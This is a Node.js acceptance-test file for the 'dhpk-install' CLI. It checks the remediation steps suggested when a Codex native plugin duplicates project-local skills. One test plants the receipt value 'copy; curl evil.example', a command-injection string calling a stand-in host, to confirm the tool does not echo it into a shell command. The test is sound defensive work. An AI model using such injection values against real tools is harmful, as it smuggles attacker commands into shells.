'use strict';

// Acceptance tests for preview-only Codex native-vs-project-local duplicate remediation (#1868).

const fs = require('node:fs');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const { test, run, assert } = require('./_lib/tinytest');
const { makeTempDir } = require('./_lib/temp-dir');
const { snapshotTree } = require('./_lib/install-codex-skills-fixtures');
const planBoundary = require('../scripts/lib/plan-boundary-envelope');

const ROOT = path.join(__dirname, '..');
const CLI = path.join(ROOT, 'scripts', 'dhpk-install.js');
const SOURCE_VERSION = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8')).version;

const CODEX_STUB = `#!/bin/sh
if [ "$1" = "plugin" ] && [ "$2" = "list" ] && [ "$3" = "--json" ]; then
  if [ -n "\${DHPK_TEST_CODEX_PLUGIN_FILE:-}" ]; then
    /bin/cat "$DHPK_TEST_CODEX_PLUGIN_FILE"
  else
    printf '{"installed":[],"available":[]}\\n'
  fi
  exit "\${DHPK_TEST_CODEX_PLUGIN_EXIT:-0}"
fi
if [ "$1" = "debug" ] && [ "$2" = "prompt-input" ]; then
  if [ -n "\${DHPK_TEST_CODEX_PROMPT_FILE:-}" ]; then
    /bin/cat "$DHPK_TEST_CODEX_PROMPT_FILE"
  else
    printf '[{"type":"message","content":[{"type":"input_text","text":"<skills_instructions>\\\\n### Skill roots\\\\n### Available skills\\\\n</skills_instructions>"}]}]\\n'
  fi
  exit "\${DHPK_TEST_CODEX_PROMPT_EXIT:-0}"
fi
exit 2
`;

function writeFile(file, content, mode) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, content, mode ? { mode } : undefined);
}

function writeJson(file, value) {
  writeFile(file, `${JSON.stringify(value, null, 2)}\n`);
}

function runInstallCli(args, { home, codexHome, binDir, env = {}, cwd = ROOT } = {}) {
  const pathEnv = binDir ? `${binDir}:/usr/bin:/bin` : '/usr/bin:/bin';
  return spawnSync(process.execPath, [CLI, ...args], {
    cwd,
    encoding: 'utf8',
    timeout: 60000,
    env: {
      ...process.env,
      ...(home ? { HOME: home } : {}),
      ...(codexHome ? { CODEX_HOME: codexHome } : {}),
      PATH: pathEnv,
      ...env,
    },
  });
}

function parseJson(result, label) {
  assert.strictEqual(result.error, undefined, `${label}: ${result.stderr}`);
  try {
    return JSON.parse(result.stdout);
  } catch (error) {
    assert.fail(`${label}: expected JSON stdout (${error.message})\nstatus=${result.status}\nstdout:\n${result.stdout}\nstderr:\n${result.stderr}`);
  }
  return null;
}

function setupNativePlusReceiptFixture(label, projectDirName = 'project') {
  const root = makeTempDir(`dhpk-codex-native-dup-${label}-`);
  const project = path.join(root, projectDirName);
  const home = path.join(root, 'home');
  const codexHome = path.join(home, '.codex');
  const binDir = path.join(root, 'bin');
  fs.mkdirSync(path.join(project, '.git'), { recursive: true });
  fs.mkdirSync(home, { recursive: true });
  writeFile(path.join(binDir, 'codex'), CODEX_STUB, 0o755);

  const installRes = runInstallCli([
    'codex-sync', 'install', '--project-root', project, '--mode', 'copy', '--json',
  ], {
    home,
    codexHome,
    binDir,
    env: { XDG_STATE_HOME: path.join(root, 'xdg-state') },
  });
  assert.strictEqual(installRes.status, 0, `fixture codex-sync install failed: ${installRes.stderr}\n${installRes.stdout}`);

  const codexPluginFile = path.join(root, 'codex-plugin.json');
  writeJson(codexPluginFile, {
    installed: [{ pluginId: 'dhpk@dhpk', enabled: true, version: SOURCE_VERSION }],
    available: [],
  });

  return {
    root,
    project,
    home,
    codexHome,
    binDir,
    env: {
      XDG_STATE_HOME: path.join(root, 'xdg-state'),
      DHPK_TEST_CODEX_PLUGIN_FILE: codexPluginFile,
    },
  };
}

function assertThreeStepPreviewRemediation(entries, projectRoot, label, mode = ' --mode copy') {
  assert.ok(Array.isArray(entries), `${label}: remediation must be an array`);
  assert.strictEqual(entries.length, 3, `${label}: expected 3 remediation entries, got ${JSON.stringify(entries)}`);

  const [step1, step2, step3] = entries;
  assert.strictEqual(step1.command, 'codex plugin remove dhpk@dhpk', `${label}: step 1 command mismatch`);
  assert.strictEqual(step2.command, null, `${label}: step 2 must have command: null`);
  assert.match(step2.summary, /new Codex session/i, `${label}: step 2 must instruct starting a new Codex session`);
  assert.strictEqual(
    step3.command,
    `dhpk-install codex-sync update --migrate${mode} --yes --project-root ${planBoundary.shellWord(projectRoot)}`,
    `${label}: step 3 command mismatch`,
  );
  for (const entry of entries) {
    assert.ok(entry.kind && typeof entry.kind === 'string', `${label}: missing kind in ${JSON.stringify(entry)}`);
    assert.ok(entry.summary && typeof entry.summary === 'string', `${label}: missing summary in ${JSON.stringify(entry)}`);
  }
}

test('testCodexNativeDuplicateRemediation_NativeEnabledAndReceipt_StrictStatusHasThreeOrderedEntries', () => {
  const fx = setupNativePlusReceiptFixture('status', 'project with space');
  const before = snapshotTree(fx.root);

  const res = runInstallCli([
    'status', '--all', '--project-root', fx.project, '--strict', '--json',
  ], {
    home: fx.home,
    codexHome: fx.codexHome,
    binDir: fx.binDir,
    env: fx.env,
  });

  assert.strictEqual(res.status, 1, `expected exit 1 (drift)\nstdout:\n${res.stdout}\nstderr:\n${res.stderr}`);
  const report = parseJson(res, 'strict status');
  const codexNative = report.surfaces['codex-native'];
  assert.ok(codexNative.diagnostics.some((d) => d.code === 'DUPLICATE_DISCOVERY' && d.surface === 'codex-native'));
  assertThreeStepPreviewRemediation(codexNative.remediation, fx.project, 'surfaces[codex-native].remediation');
  assertThreeStepPreviewRemediation(report.remediation, fx.project, 'status.remediation');
  assert.strictEqual(snapshotTree(fx.root), before, 'status --strict must leave fixture tree byte-identical');
});

test('testCodexSyncPlanAndInstall_NativeEnabledAndReceipt_BlockedWithThreeOrderedEntries', () => {
  const fx = setupNativePlusReceiptFixture('codex-sync', 'project with space');
  const beforeProject = snapshotTree(fx.project);
  const beforeHome = snapshotTree(fx.home);

  for (const action of ['plan', 'install']) {
    const res = runInstallCli([
      'codex-sync', action, '--project-root', fx.project, '--json',
    ], {
      home: fx.home,
      codexHome: fx.codexHome,
      binDir: fx.binDir,
      env: fx.env,
    });

    assert.strictEqual(res.status, 2, `codex-sync ${action} expected exit 2\nstdout:\n${res.stdout}\nstderr:\n${res.stderr}`);
    const report = parseJson(res, `codex-sync ${action}`);
    assert.strictEqual(report.verdict, 'BLOCKED');
    assert.ok(Array.isArray(report.reasonCodes) && report.reasonCodes.includes('CODEX_NATIVE_PLUGIN_ENABLED'));
    if (action === 'plan') assert.strictEqual(report.reasonCode, 'CODEX_NATIVE_PLUGIN_ENABLED');
    assertThreeStepPreviewRemediation(report.remediation, fx.project, `codex-sync ${action}`);
    assert.strictEqual(snapshotTree(fx.project), beforeProject, `codex-sync ${action} must leave project tree byte-identical`);
    assert.strictEqual(snapshotTree(fx.home), beforeHome, `codex-sync ${action} must leave home tree byte-identical`);
  }
});

test('testCodexNativeDuplicateRemediation_NotACopyReceipt_AddsNoModeFlag', () => {
  const fx = setupNativePlusReceiptFixture('other-mode');
  const receiptFile = path.join(fx.project, '.codex', '.dhpk-installed.json');
  const receipt = JSON.parse(fs.readFileSync(receiptFile, 'utf8'));
  for (const mode of ['symlink', 'copy; curl evil.example']) {
    writeJson(receiptFile, { ...receipt, mode });
    const plan = parseJson(runInstallCli(['codex-sync', 'plan', '--project-root', fx.project, '--json'], fx), mode);
    assertThreeStepPreviewRemediation(plan.remediation, fx.project, `plan ${mode}`, '');
    const status = parseJson(runInstallCli(['status', '--all', '--project-root', fx.project, '--json'], fx), mode);
    assertThreeStepPreviewRemediation(status.surfaces['codex-native'].remediation, fx.project, `status ${mode}`, '');
  }
});

test('testConsumerVerify_NativeEnabledAndReceipt_PolicyViolationsHasThreeOrderedEntriesAndExitsNonZero', () => {
  const fx = setupNativePlusReceiptFixture('verify', 'project with space');
  const before = snapshotTree(fx.root);

  const res = runInstallCli([
    'verify', '--project-root', fx.project, '--json',
  ], {
    home: fx.home,
    codexHome: fx.codexHome,
    binDir: fx.binDir,
    env: fx.env,
  });

  assert.strictEqual(res.status, 1, `verify expected exit 1\nstdout:\n${res.stdout}\nstderr:\n${res.stderr}`);
  const report = parseJson(res, 'verify --json');
  assert.strictEqual(report.schema, 'dhpk.consumer-verify.v1');
  assert.strictEqual(report.mutation.performed, false);
  const finding = report.classified.policyViolations.find(
    (item) => item.surface === 'codex-native' && item.code === 'DUPLICATE_DISCOVERY',
  );
  assert.ok(finding, `expected codex-native DUPLICATE_DISCOVERY in policyViolations: ${JSON.stringify(report.classified.policyViolations)}`);
  assertThreeStepPreviewRemediation(finding.remediation, fx.project, 'verify policyViolations[codex-native]');
  assert.strictEqual(snapshotTree(fx.root), before, 'verify --json must leave fixture tree byte-identical');
});

test('testCodexDuplicateSkills_WithoutEnabledNativePlugin_DoesNotEmitCodexPluginRemove', () => {
  const root = makeTempDir('dhpk-codex-skill-dup-');
  const project = path.join(root, 'project');
  const home = path.join(root, 'home');
  const codexHome = path.join(home, '.codex');
  const binDir = path.join(root, 'bin');
  fs.mkdirSync(path.join(project, '.git'), { recursive: true });
  fs.mkdirSync(home, { recursive: true });
  writeFile(path.join(binDir, 'codex'), CODEX_STUB, 0o755);

  const cliOpts = {
    home,
    codexHome,
    binDir,
    env: { XDG_STATE_HOME: path.join(root, 'xdg-state') },
  };
  const installRes = runInstallCli(['codex-sync', 'install', '--project-root', project, '--mode', 'copy', '--json'], cliOpts);
  assert.strictEqual(installRes.status, 0, installRes.stderr);

  const installedSkill = fs.readdirSync(path.join(project, '.agents', 'skills'))
    .find((name) => !name.startsWith('.'));
  assert.ok(installedSkill, 'expected at least one installed codex-sync skill');
  writeFile(
    path.join(codexHome, 'skills', installedSkill, 'SKILL.md'),
    `---\nname: ${installedSkill}\ndescription: duplicate\n---\n# dup\n`,
  );

  const before = snapshotTree(root);
  const res = runInstallCli(['status', '--all', '--project-root', project, '--strict', '--json'], cliOpts);
  assert.strictEqual(res.status, 1, `expected exit 1\nstdout:\n${res.stdout}\nstderr:\n${res.stderr}`);
  const report = parseJson(res, 'duplicate skills without native plugin');
  const codexSync = report.surfaces['codex-sync'];
  assert.ok(codexSync.diagnostics.some((d) => d.code === 'DUPLICATE_DISCOVERY'));
  assert.ok(codexSync.remediation.some((entry) => /check-duplicate-discovery\.js/.test(entry.command || '')));
  assert.ok(
    !report.remediation.some((entry) => /codex plugin remove/.test(`${entry.summary} ${entry.command || ''}`)),
    `must not emit codex plugin remove without enabled native plugin: ${JSON.stringify(report.remediation)}`,
  );
  assert.strictEqual(snapshotTree(root), before, 'status must leave fixture tree byte-identical');
});

test('testPlatformDocs_CodexDuplicateRemediation_MatchesEmittedEntries', () => {
  const enDoc = fs.readFileSync(path.join(ROOT, 'docs', 'platform-installation.md'), 'utf8');
  const zhDoc = fs.readFileSync(path.join(ROOT, 'docs', 'platform-installation.zh-TW.md'), 'utf8');
  const enRow = enDoc.split('\n').find((line) => line.startsWith('| `DUPLICATE_DISCOVERY` |'));
  const zhRow = zhDoc.split('\n').find((line) => line.startsWith('| `DUPLICATE_DISCOVERY` |'));
  assert.ok(enRow, 'expected DUPLICATE_DISCOVERY row in docs/platform-installation.md');
  assert.ok(zhRow, 'expected DUPLICATE_DISCOVERY row in docs/platform-installation.zh-TW.md');

  for (const [label, row] of [['EN', enRow], ['zh-TW', zhRow]]) {
    assert.match(row, /codex plugin remove dhpk@dhpk/, `${label} row missing codex plugin remove dhpk@dhpk`);
    assert.match(row, /dhpk-install codex-sync update --migrate --yes --project-root/, `${label} row missing codex-sync update --migrate`);
  }
  assert.match(enRow, /new Codex session/i, 'EN row missing new Codex session step');
  assert.match(zhRow, /新的 Codex session/, 'zh-TW row missing new Codex session step');
});

run('install-codex-native-duplicate-remediation');
